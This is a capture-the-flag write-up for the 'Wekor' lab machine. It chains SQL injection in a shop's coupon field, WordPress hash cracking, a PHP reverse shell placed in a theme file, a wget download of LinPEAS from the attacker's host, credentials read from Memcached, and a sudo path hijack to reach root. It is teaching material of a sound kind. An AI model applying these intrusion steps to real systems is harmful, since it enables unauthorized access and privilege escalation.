# Wekor — From a Coupon Field to Root

> **Machine:** Wekor  
> **Target:** `10.48.182.60` (initial address supplied for the lab)  
> **Approach:** Web enumeration → SQL injection → WordPress credentials → theme editor → reverse shell → internal service discovery → user access → sudo path hijack  
> **Environment:** Kali Linux  
>
> *This is a chronological account of the route I took, including the dead ends and small mistakes that shaped the investigation. Some screenshots are cropped or have been censored; the captions describe only what is visible. Steps for which I did not upload a screenshot are documented from my notes.*

---

## 1. Starting with the IP

I was given a single IP address, so I started with the usual first question: **what is listening?**

I ran an Nmap scan against the target. The important result was that two ports were open:

- `22/tcp` — SSH
- `80/tcp` — HTTP

That gave me two possible directions. SSH was worth keeping in mind, but with a web server exposed on port 80, I decided to start with the website.

![Initial Nmap enumeration showing the exposed services](images/01-nmap-enumeration.png)

## 2. The website that looked like almost nothing

I opened the target in Firefox. The landing page was nearly empty: a plain page with the text **“Welcome Internet User!”** at the top.

I checked the page source, expecting to find a comment, a hidden path, or some other clue. Nothing useful stood out. Rather than spending too long staring at an empty page, I moved to a standard web-enumeration check: `robots.txt`.

![The minimal landing page](images/02-initial-webpage.png)

## 3. `robots.txt` gave me somewhere to look

The `robots.txt` file contained several disallowed paths:

```text
Disallow: /workshop/
Disallow: /root/
Disallow: /lol/
/agent/
/feed
/crawler
/boot
/comingreallysoon
/interesting
```

Some of the paths did not lead anywhere useful; a few returned errors, while others displayed a page. The one that mattered was:

`/comingreallysoon/`

That page contained a message saying the latest website had been moved to **`/it-next/`**. So the path I needed was `/it-next` — not `/somethingnew`.

![The robots.txt entries discovered during enumeration](images/03-robots-txt.png)

![The coming-soon page points towards the new website](images/04-comingreallysoon-redirect.png)

## 4. A shopping site — and a coupon field

At `/it-next/`, I found a much more complete website: an IT services storefront with navigation, products, and a shopping cart.

I tried the site's search feature first, but it did not reveal anything useful. While exploring the shopping flow, I noticed a coupon-code field on the cart page. That gave me an input worth testing.

![The `/it-next/` storefront](images/05-it-next-storefront.png)

I entered a test coupon and watched the request. The coupon form submitted a `POST` request to:

```http
POST /it-next/it_cart.php HTTP/1.1
```

The request body contained two parameters:

```text
coupon_code=abc&apply_coupon=Apply+Coupon
```

I intercepted the request in Burp Suite and sent it to Repeater so I could inspect and reproduce it. The coupon value was the parameter I wanted to investigate.

![The cart page and coupon-code response](images/06-coupon-functionality.png)

![The intercepted POST request in Burp Suite](images/07-burp-intercepted-request.png)

## 5. Testing the coupon parameter with SQLMap

I saved the intercepted request to a file and supplied that request to SQLMap. One detail worth recording: in this application, the `#` comment marker worked with the tested payloads, while `--` did not behave as expected in my attempts. I kept the original request structure intact so that SQLMap could test the actual POST parameter.

The initial SQLMap run reported several injection techniques for `coupon_code`, including:

- Boolean-based blind SQL injection
- Error-based SQL injection
- Time-based blind SQL injection
- UNION-query injection

SQLMap also warned that the server had returned an HTTP `501` response during testing. That warning did not prevent it from resuming the identified injection point and retrieving database information.

![SQLMap identifying injection behaviour in the coupon parameter](images/09-sqlmap-injection-detection.png)

The backend was identified as **MySQL**. I enumerated the available databases and found one named `wordpress`.

![SQLMap listing the available databases](images/10-sqlmap-database-enumeration.png)

I then enumerated the tables in the `wordpress` database. Among the results was the familiar WordPress user table:

`wp_users`

That was the next lead.

![The WordPress database tables, including `wp_users`](images/11-wordpress-table-enumeration.png)

## 6. The database gave me a WordPress account

I dumped the relevant user information from `wordpress.wp_users`. The output included usernames, password hashes, and a WordPress site URL. The site URL pointed to:

`site.wekor.thm/wordpress`

I added the hostname-to-IP mapping to `/etc/hosts`, so the domain would resolve to the target from my Kali machine, and then opened the WordPress site in the browser.

The password column contained a WordPress-style password hash. I saved the hash to a file and used John the Ripper with a wordlist to attempt a dictionary crack.

John recovered the password:

```text
soccer13
```

![The extracted WordPress user records and password hashes](images/14-wordpress-user-hashes.png)

![John the Ripper successfully recovering the password](images/15-john-cracked-password.png)

With the username and recovered password, I logged into the WordPress site.

![The WordPress site reached through the hostname in the database](images/16-wordpress-site.png)

## 7. From WordPress access to a shell

Once logged in, I explored what the account could do. The account had access to the WordPress theme editor. That was significant: editing a PHP theme file could provide a route from authenticated WordPress access to code execution on the server.

I opened the theme editor and selected the theme's `404.php` file. I used the PHP reverse-shell script from the `pentestmonkey/php-reverse-shell` GitHub repository, configured it for my listener address and port, and placed the code in the theme file.

![The PHP reverse-shell source used for the theme-file modification](images/17-reverse-shell-source.png)

I started a Netcat listener on my Kali machine and then triggered the modified page on the target. The callback arrived. The shell was running as:

```text
www-data
```

This was a foothold, not yet the level of access I wanted.

![The reverse-shell session showing a connection as `www-data`](images/18-reverse-shell-session.png)

## 8. First foothold: understanding the shell

I began with basic situational awareness: checking the current identity, listing directories, and exploring the filesystem.

One of my early attempts was to move into the `Orka` home directory. It did not work. I could see the top-level filesystem and inspect some locations, but I could not simply `cd` into the user directory as `www-data`.

That was a useful reminder: a successful reverse shell does not mean the compromised account has permission to browse every directory. I needed to understand the account's boundaries and look for another route.

## 9. Enumerating the machine with LinPEAS

I used LinPEAS to look for privilege-escalation opportunities. My first attempt to download it failed because I had not established the file server correctly. The connection was refused.

I corrected that by starting a simple HTTP server on my Kali machine from the directory containing `linpeas.sh`:

```bash
python3 -m http.server 8000
```

Then, from the target shell, I downloaded the script from my Kali machine's VPN address and port:

```bash
wget http://<KALI_TUN0_IP>:8000/linpeas.sh
```

The transfer succeeded. I could then run the enumeration script and review its findings.

![The LinPEAS file being served from Kali and downloaded by the target](images/19-linpeas-transfer.png)

![LinPEAS output from the target enumeration](images/20-linpeas-enumeration.png)

I also wanted to check whether any internal services were exposed locally. The service discovery revealed **Memcached on port `11211`**. This was not one of the two services visible in the initial external scan; it was an internal service worth investigating from the foothold. The LinPEAS output also records the local listeners and the available network-interface/sniffing checks.

![LinPEAS output showing local services and network-interface checks](images/21-linpeas-internal-services.png)

## 10. Memcached: the clue to the `Orka` account

I connected to the Memcached service on port `11211` using Telnet and inspected the accessible cache data. The cache exposed the `Orka` username and its associated password. The following screenshots show the cache responses and the subsequent switch from the `www-data` shell to the `Orka` account.

![Memcached returning the Orka username](images/22-memcached-orka-username.png)

![Memcached returning the Orka password](images/23-memcached-orka-password.png)

![Successful switch from the www-data shell to Orka](images/24-orka-user-switch.png)

That was the missing piece. Instead of trying to force access to `/home/Orka` from the restricted `www-data` shell, I now had credentials to authenticate as the actual user.

I used those credentials to log in as `Orka` and retrieved the user flag.

> **User flag:** `[REDACTED]`

The user-flag retrieval is shown below. The flag value has been redacted from the screenshot.

![Orka home directory and user flag retrieval, with the flag redacted](images/25-user-flag-redacted.png)

## 11. `sudo -l`: the path to root

With a shell as `Orka`, I checked the account's sudo permissions:

```bash
sudo -l
```

The output showed that `Orka` could run the following path as root:

```text
/home/Orka/Desktop/bitcoin
```

At first glance, this looked like a straightforward opportunity: a user-controlled executable was apparently allowed to run with elevated privileges. But my first attempts did not work.

I tried moving or executing the file directly, and I also tried using the path as it existed. The problem was not simply the command itself. The important detail was the **directory path** that sudo was configured to trust.

### The directory-level mistake

The home directory already contained a `Desktop` directory. The sudo rule referred to a binary at a fixed pathname inside that directory:

`/home/Orka/Desktop/bitcoin`

I could not get the original file replacement/execution approach to work as I expected. So I changed the directory layout instead:

1. I moved the existing `Desktop` directory out of the way by renaming it to `test`.
2. I created a new directory named `Desktop`.
3. I placed a copy of `/bin/bash` at the exact pathname expected by the sudo rule:

   ```bash
   cp /bin/bash ./Desktop/bitcoin
   ```

4. I invoked that pathname through the permitted sudo command.

The key was that sudo's rule still referred to the same absolute path, but the `Desktop` directory at that path was now the one I had created. The executable resolved at the trusted pathname was therefore no longer the original file.

In other words, I did not need to change the sudoers entry. I changed what the filesystem presented at the path that entry trusted.

This is the important lesson from the final escalation: **a sudo rule that trusts a path can become dangerous when an unprivileged user can manipulate a directory component of that path.** The security boundary was not only about whether I could write to the original binary; it was also about whether I could replace the directory structure that led to it.

After invoking the replacement through sudo, I obtained a root shell and read `root.txt`.

> **Root flag:** `[REDACTED]`

The final screenshot records the directory replacement, execution through the permitted sudo path, and retrieval of `root.txt`. The flag value has been redacted.

![Final sudo path escalation and root flag retrieval, with the flag redacted](images/26-root-flag-redacted.png)

---

## 12. What made the route interesting

Looking back, this machine was not one single exploit. It was a chain of small discoveries:

1. **Web enumeration:** the initial page looked empty, but `robots.txt` disclosed paths worth checking.
2. **Application testing:** the coupon parameter exposed SQL injection.
3. **Credential recovery:** the WordPress database provided a password hash and the hostname of the WordPress site.
4. **Authenticated code execution:** the WordPress theme editor provided a way to place a PHP reverse shell.
5. **Post-exploitation enumeration:** the first shell was only `www-data`, so I had to respect its filesystem permissions and keep enumerating.
6. **Internal service discovery:** Memcached on port `11211` exposed the information needed to move to `Orka`.
7. **Privilege escalation:** the sudo rule trusted a pathname whose directory component I could replace.

There were a few false starts along the way: checking a page source that had nothing useful, trying paths that did not lead anywhere, hitting an HTTP `501` warning during SQLMap testing, attempting to enter `Orka`'s home directory from the wrong account, and initially failing to transfer LinPEAS because the HTTP server was not listening where I expected.

None of those attempts was wasted. Each one narrowed the problem down.

The biggest lesson for me was that enumeration is not just running tools and collecting output. It is connecting the results. The database URL led to the WordPress hostname; the WordPress permissions led to a reverse shell; the limited shell led to internal service discovery; and the sudo path led to the final filesystem-level privilege escalation.

**The final click moment was realizing that I did not have to overwrite the binary that sudo trusted. I could change what existed at the path sudo trusted.**

---

## Appendix: evidence and screenshot notes

The images in this write-up are the screenshots supplied for this draft, renamed and placed under `images/`. Some are cropped or partially obscured by overlapping windows. The six additional screenshots provide evidence for the local-service checks, Memcached responses, `Orka` login, user-flag retrieval, and final sudo escalation. The user and root flag values are redacted.

### Useful commands and paths recorded during the investigation

```bash
# Initial service scan
nmap -sC -sV -p- 10.48.182.60

# Local hostname resolution (add the target mapping)
sudo nano /etc/hosts

# Serve LinPEAS from Kali
python3 -m http.server 8000

# Download LinPEAS from the target shell
wget http://<KALI_TUN0_IP>:8000/linpeas.sh

# Check sudo permissions as Orka
sudo -l
```

*Only run these techniques against systems you own or are explicitly authorized to test.*
